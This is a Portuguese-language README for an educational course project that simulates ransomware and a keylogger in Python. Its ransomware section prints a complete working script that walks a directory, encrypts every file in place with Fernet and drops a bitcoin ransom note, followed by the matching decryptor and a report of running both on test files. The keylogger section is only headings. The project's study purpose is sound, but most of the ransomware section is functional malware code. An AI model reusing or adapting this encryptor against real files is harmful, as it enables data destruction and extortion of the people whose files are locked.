# Simula-o-de-Ransomware-e-Keylogger-em-Python

## Sumário
- [Introdução](#1-introdução)
- [Ransomware](#2-ransomware)
- [Keylogger](#3-keylogger)

# 1 Introdução

Projeto educacional desenvolvido em Python com o objetivo de estudar e simular o funcionamento de dois tipos de malware: ransomware e keylogger. O projeto apresenta uma análise técnica dos códigos, explorando seus mecanismos de funcionamento, possíveis impactos e estratégias de detecção, prevenção e mitigação.

Malware é um software desenvolvido com intenção maliciosa, como roubar informações, espionar usuários ou comprometer o funcionamento de um sistema ou rede de computadores. Essas ameaças podem afetar a confidencialidade, a integridade e a disponibilidade dos dados. Alguns exemplos de malware são vírus, worms, spywares e trojans. Neste projeto, serão analisados dois tipos específicos de malware: ransomware e keylogger.

- **Ransomware** - malware capaz de criptografar arquivos, impedindo o acesso aos seus conteúdos. Geralmente, é utilizado em ataques nos quais o criminoso exige um pagamento para supostamente fornecer a chave de descriptografia e permitir a recuperação dos dados.

- **Keylogger** - malware capaz de registrar as teclas pressionadas pelo usuário, armazenando as informações capturadas em arquivos. Esses registros podem conter dados sensíveis, como senhas e mensagens, e posteriormente podem ser enviados ao atacante.

**OBSERVAÇÃO:** Os códigos analisados neste projeto possuem finalidade exclusivamente educacional e foram disponibilizados durante o curso Santander - Cibersegurança do Zero à Prática, oferecido pela DIO.me. Os exemplos são utilizados para fins de estudo e análise técnica, devendo ser executados exclusivamente em ambientes controlados e com autorização. Seu uso para atividades maliciosas ou para comprometer sistemas e informações de terceiros não é permitido.

# 2 Ransomware

## 2.1 Analise do código

### Bibliotecas

``` Python
from cryptography.fernet import Fernet
import os
```

- ``cryptography.fernet``: disponibiliza a classe Fernet, utilizada para realizar criptografia e descriptografia simétricas, garantindo também a integridade e autenticidade dos dados.
- ``os``: módulo que permite interagir com o sistema operacional, incluindo a navegação por diretórios e a manipulação de caminhos de arquivos.

### Geração e armazenamento da chave

``` Python
def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
```

- A função gera uma chave criptográfica por meio do método ``Fernet.generate_key()``. Essa chave será utilizada tanto na criptografia quanto na descriptografia dos arquivos. Posteriormente, ela é armazenada no arquivo chave.key, aberto em modo de escrita binária (``wb``).

### Carregamento da chave

``` Python
def carregar_chave():
    return open("chave.key", "rb").read()
```

- Função responsável por recuperar a chave criptográfica armazenada anteriormente no arquivo ``chave.key``. A leitura é realizada em modo binário (``rb``), preservando o formato original da chave para utilização nas operações de criptografia e descriptografia.

### Processo de criptografia

``` Python
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
```

- A função recebe o caminho de um arquivo e a chave criptográfica. Inicialmente, instancia o objeto Fernet e realiza a leitura dos dados originais em formato binário. Em seguida, utiliza o método encrypt() para criptografar o conteúdo. Por fim, o arquivo original é sobrescrito pelos dados criptografados, impedindo o acesso ao conteúdo original sem a chave correspondente.

### Localização dos arquivos

``` Python
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
```

- A função percorre recursivamente o diretório informado por meio de ``os.walk()``, identificando os arquivos presentes nas pastas e subpastas. Para cada arquivo encontrado, utiliza ``os.path.join()`` para construir seu caminho completo.

- A condição ``if`` aplica filtros para ignorar arquivos com o nome ``ransomware.py`` e arquivos cuja extensão termina em ``.key``. Os demais caminhos são adicionados à lista, que posteriormente é retornada pela função.

### Criação da mensagem de resgate

``` Python
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")
```

- A função cria um arquivo de texto chamado LEIA ISSO.txt, contendo uma mensagem informando que os arquivos foram criptografados e exigindo um pagamento em Bitcoin para supostamente fornecer a chave de recuperação. Essa mensagem representa uma característica comum dos ataques de ransommware, nos quais os criminosos utilizam ameaças e exigências financeiras para tentar extorquir as vítimas.

### Função principal 

``` Python
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografos!")
```

- A função executa as seguintes operações:
1. Chama ``gerar_chave()`` para criar e armazenar a chave criptográfica.
2. Chama ``carregar_chave()`` para recuperar a chave armazenada.
3. Chama ``encontrar_arquivos()`` para localizar os arquivos dentro do diretório test_files.
4. Percorre a lista de arquivos e chama ``criptografar_arquivo()`` para realizar a criptografia de cada um.
5. Chama ``criar_mensagem_resgate()`` para gerar o arquivo com a mensagem de resgate.
6. Exibe uma mensagem no console indicando o término da execução.

### Execução direta

``` Python
if __name__=="__main__":
    main()
```

- A condição ``if __name__ == "__main__"`` garante que a função principal seja executada quando o script for iniciado diretamente.

## 2.2 Executando o script

Após a execução do script, a mensagem "Ransomware executado! Arquivos criptografados!" foi exibida no terminal, indicando que o programa chegou ao final de sua execução.

Para o experimento, foram utilizados dois arquivos de teste (``dados_confidenciais.txt`` e ``senhas.txt``), contendo informações fictícias que simulam dados de um possível alvo.

Após a execução, foi possível verificar que o conteúdo original dos arquivos havia sido substituído pelos dados criptografados, tornando suas informações ilegíveis sem a utilização da chave correspondente.

Esse comportamento representa uma das principais características de um ataque de ransomware: impedir que a vítima acesse seus próprios arquivos e, posteriormente, exigir uma quantia em dinheiro como condição para supostamente fornecer os meios necessários para a recuperação dos dados.

## 2.3 Análise do código de descriptografia

### Bibliotecas

``` Python
from cryptography.fernet import Fernet
import os
```

- Serão utilizadas as mesmas bibliotecas do código de criptografia, Fernet para realizar a descriptografia simétrica e OS para interagir com o sistema operacional, utilizada para procurar os arquivos a serem descriptografados.

### Carregar a chave

``` Python
def carregar_chave():
    return open("chave.key", "rb").read()
```

- Função identica ao código anterior, responsável por recuperar a chave criptográfica armazenada no arquivo ``chave.key``. 

### Processo de descriptografia

``` Python
def descriptografar_arquivo(arquivo,chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)
```

- A função recebe o caminho de um arquivo e a chave criptográfica. Inicialmente, instancia o objeto Fernet e realiza a leitura dos dados criptografados em formato binário. Em seguida, utiliza o método ``decrypt()`` para descriptografar o conteúdo, verificando também sua integridade e autenticidade. Por fim, o arquivo original é sobrescrito pelos dados recuperados, permitindo novamente o acesso ao seu conteúdo.

### Localização dos arquivos

``` Python
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
```

- Função idêntica à utilizada no código anterior, responsável por percorrer o diretório informado e identificar os arquivos que serão submetidos à descriptografia. Assim como na etapa de criptografia, utiliza `os.walk()` para percorrer as pastas e `os.path.join()` para construir os caminhos completos. A condição `if` ignora o script especificado e os arquivos com extensão `.key`, adicionando os demais arquivos à lista.

### Função principal

``` Python
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")
```

- A função executa as seguintes operações:
1. Chama ``carregar_chave()`` para recuperar a chave armazenada.
2. Chama ``encontrar_arquivos()`` para localizar os arquivos dentro do diretório test_files.
3. Percorre a lista de arquivos e chama ``decriptografar_arquivo()`` para realizar a criptografia de cada um.
4. Exibe uma mensagem no console indicando o término da execução.
 
### Execução direta

``` Python
if __name__=="__main__":
    main()
```

- A condição ``if __name__ == "__main__"`` garante que a função principal seja executada quando o script for iniciado diretamente.

## 2.4 Execução do script de descriptografia

pós a execução do script, a mensagem "Arquivos restaurados com sucesso" foi exibida no terminal, indicando que o programa chegou ao final de sua execução.

Os dois arquivos de teste que haviam sido criptografados (``dados_confidenciais.txt e senhas.txt``) foram descriptografados com sucesso, recuperando seus conteúdos originais.

Com isso, foi possível verificar o funcionamento do processo inverso de criptografia, demonstrando que a utilização da chave correspondente permite recuperar os dados protegidos pelo Fernet.

# 3 Keylogger

## 3.2 Análise do código

